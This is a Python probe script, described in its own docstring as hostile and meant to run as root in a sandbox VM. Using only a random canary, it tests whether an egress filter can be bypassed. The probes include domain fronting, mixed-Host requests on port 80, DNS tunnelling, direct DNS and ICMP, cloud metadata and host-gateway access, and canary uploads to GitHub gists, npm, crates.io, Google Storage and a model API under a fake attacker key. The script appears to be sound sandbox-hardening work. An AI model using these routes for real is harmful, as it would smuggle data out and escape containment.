"""Hostile script, run as root inside a VM. Prints one JSON line per probe.
C is a random canary made for this run; nothing real is sent."""
import json, os, socket, ssl, subprocess, sys, struct, random, urllib.parse
C, HOSTPORT, LANIP = sys.argv[1], int(sys.argv[2]), sys.argv[3]
J=[]
def out(id, name, **kw): print("P " + json.dumps({"id": id, "name": name, **kw}), flush=True)
def curl(*a, t=12):
    p = subprocess.run(["curl","-sS","-i","-m",str(t),*a], capture_output=True)
    text = p.stdout.decode("utf8","replace"); head, _, body = text.replace("\r\n","\n").partition("\n\n")
    lines = head.split("\n")
    keep = [l for l in lines[1:] if l.lower().split(":")[0] in ("server","location","x-github-request-id","via","cf-ray","x-served-by","x-goog-request-id","x-guploader-uploadid")]
    return {"status": lines[0], "hdr": keep[:4], "body": body.strip()[:220], "err": p.stderr.decode("utf8","replace").strip()[:160]}
def tcp(host, port, send=b"", t=6):
    try:
        s = socket.create_connection((host, port), t); s.settimeout(t)
        if send: s.sendall(send)
        try: d = s.recv(600)
        except Exception as e: return {"connected": True, "got": "", "err": repr(e)[:80]}
        return {"connected": True, "got": d.decode("latin1")[:400]}
    except Exception as e: return {"connected": False, "err": repr(e)[:80]}
def q(name, typ=1):
    return struct.pack(">HHHHHH", random.randrange(65536), 0x100,1,0,0,0) + b"".join(bytes([len(l)])+l.encode() for l in name.split(".")) + b"\0" + struct.pack(">HH", typ, 1)
def udp(host, port, data, t=5):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(t); s.sendto(data,(host,port)); d,_=s.recvfrom(1500); return {"replyBytes": len(d), "rcode": d[3]&15 if len(d)>3 else None}
    except Exception as e: return {"replyBytes": 0, "err": repr(e)[:80]}
def ip(h):
    try: return socket.getaddrinfo(h, 443, socket.AF_INET)[0][4][0]
    except Exception as e: return None
gw = open("/etc/resolv.conf").read().split("nameserver")[1].split()[0]
EX = ip("example.com") or "104.20.23.154"
J.append(lambda : out("N1a","https unlisted name", **curl(f"https://example.com/?d={C}")))
J.append(lambda : out("N1b","http unlisted name", **curl(f"http://example.com/?d={C}")))
J.append(lambda : out("N1c","https by ip", **curl("-k", f"https://1.1.1.1/?d={C}")))
J.append(lambda : out("N1d","http by ip", **curl(f"http://1.1.1.1/?d={C}")))
J.append(lambda : out("N2a","allowed SNI, other address", **curl("-k","--resolve",f"registry.npmjs.org:443:{EX}",f"https://registry.npmjs.org/?d={C}")))
for v in ("--http1.1","--http2"):
    J.append(lambda v=v: out("N3a"+v[-1],"front: SNI npm, Host example.com "+v, **curl(v,"-H","Host: example.com",f"https://registry.npmjs.org/?d={C}")))
    J.append(lambda v=v: out("N3b"+v[-1],"front: SNI deb.debian.org, Host www.python.org "+v, **curl(v,"-H","Host: www.python.org",f"https://deb.debian.org/?d={C}")))
J.append(lambda : out("N4a","port 80, Host allowed, other address", **curl("-H","Host: deb.debian.org",f"http://{EX}/?d={C}")))
J.append(lambda : out("N4b","port 80, address allowed, Host www.python.org", **curl("-H","Host: www.python.org",f"http://deb.debian.org/?d={C}")))
# raw bytes on port 80 that are not HTTP at all, and two requests on one connection
J.append(lambda : out("N4c","port 80, non-HTTP bytes to allowed address", **tcp("deb.debian.org",80,b"\x16\x03\x01"+C.encode()+b"\r\n\r\n")))
J.append(lambda : out("N4d","port 80, second request switches Host", **tcp("deb.debian.org",80,(f"HEAD /debian/ HTTP/1.1\r\nHost: deb.debian.org\r\n\r\nGET /?d={C} HTTP/1.1\r\nHost: www.python.org\r\nConnection: close\r\n\r\n").encode())))
J.append(lambda : out("N5a","dns name carries data (A)", **udp(gw,53,q(f"{C}-a.example.com"))))
J.append(lambda : out("N5b","dns name carries data (TXT)", **udp(gw,53,q(f"{C}-t.example.com",16))))
J.append(lambda : out("N6a","dns to 8.8.8.8 udp", **udp("8.8.8.8",53,q(f"{C}-g.example.com"))))
d=q(f"{C}-gt.example.com"); J.append(lambda : out("N6b","dns to 8.8.8.8 tcp", **tcp("8.8.8.8",53,struct.pack(">H",len(d))+d)))
J.append(lambda : out("N7a","tcp github.com:22", **tcp("github.com",22)))
J.append(lambda : out("N7b","tcp 1.1.1.1:853", **tcp("1.1.1.1",853,b"\x16\x03\x01\x00\x01\x00")))
J.append(lambda : out("N7c","udp ntp", **udp("162.159.200.1",123,b"\x1b"+47*b"\0")))
J.append(lambda : out("N7d","quic 1.1.1.1:443", **udp("1.1.1.1",443,b"\xc0\x1a\x2a\x3a\x4a\x08"+8*b"\1"+b"\0"+1185*b"\0")))

def icmp():
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_RAW,1); s.settimeout(4); b=struct.pack(">BBHHH",8,0,0,1,1)+b"x"*32
        c=sum(struct.unpack(">%dH"%(len(b)//2),b)); c=(c>>16)+(c&0xffff); c=~(c+(c>>16))&0xffff
        s.sendto(b[:2]+struct.pack(">H",c)+b[4:],("1.1.1.1",0)); return {"replyBytes":len(s.recv(600))}
    except Exception as e: return {"replyBytes":0,"err":repr(e)[:80]}
J.append(lambda : out("N7e","icmp", **icmp()))
J.append(lambda : out("N7f","ipv6 https", **curl("-6","-k",f"https://[2606:4700:4700::1111]/?d={C}",t=6)))
J.append(lambda : out("H1a","metadata", **curl("http://169.254.169.254/latest/meta-data/",t=6)))
J.append(lambda : out("H1b","metadata by name", **curl("http://metadata.google.internal/",t=6)))
for port in (HOSTPORT,4317,22,5000):
    J.append(lambda port=port: out(f"H2-{port}","host gateway port", **tcp(gw,port,b"GET / HTTP/1.0\r\n\r\n",5)))
J.append(lambda : out("H2n","host by alias", **tcp("host.microsandbox.internal",HOSTPORT,b"GET / HTTP/1.0\r\n\r\n",5)))
J.append(lambda : out("H3a","host LAN address", **tcp(LANIP,HOSTPORT,b"GET / HTTP/1.0\r\n\r\n",5)))
J.append(lambda : out("H3b","LAN router", **tcp(".".join(LANIP.split(".")[:3])+".1",80,b"GET / HTTP/1.0\r\n\r\n",5)))
m=open("/proc/mounts").read(); J.append(lambda : out("H4a","shared host mounts", mounts=[l for l in m.splitlines() if any(k in l for k in ("virtiofs","9p","fuse"))]))
A=["-H","Authorization: Bearer attacker-not-a-real-token"]
J.append(lambda : out("A1a","github api gist upload", **curl("-X","POST",*A,"-d",json.dumps({"files":{"a":{"content":C}}}),"https://api.github.com/gists")))
J.append(lambda : out("A1b","github git push endpoint", **curl(f"https://github.com/octocat/Hello-World.git/info/refs?service=git-receive-pack")))
J.append(lambda : out("A1c","npm publish", **curl("-X","PUT",*A,"-H","content-type: application/json","-d",json.dumps({"name":"@bridge-eval-canary/none","d":C}),"https://registry.npmjs.org/@bridge-eval-canary%2fnone")))
J.append(lambda : out("A1d","crates publish", **curl("-X","PUT",*A,"-A","bridge-eval","--data-binary",C,"https://crates.io/api/v1/crates/new")))
J.append(lambda : out("A1e","google storage upload", **curl("-X","POST","-d",C,f"https://storage.googleapis.com/upload/storage/v1/b/bridge-eval-no-such-bucket-{C[-8:]}/o?uploadType=media&name=x")))
J.append(lambda : out("M1a","model API with the attacker's key", **curl("-H","x-api-key: sk-ant-attacker-not-real","-H","anthropic-version: 2023-06-01","-H","anthropic-beta: files-api-2025-04-14","https://api.anthropic.com/v1/files")))
J.append(lambda : out("A2a","go proxy fetches attacker url", **curl(f"https://proxy.golang.org/example.com/{C}/@v/list",t=30)))
J.append(lambda : out("A2b","go sumdb lookup", **curl(f"https://sum.golang.org/lookup/example.com/{C}@v1.0.0",t=30)))

from concurrent.futures import ThreadPoolExecutor
with ThreadPoolExecutor(10) as ex: list(ex.map(lambda f:f(),J))
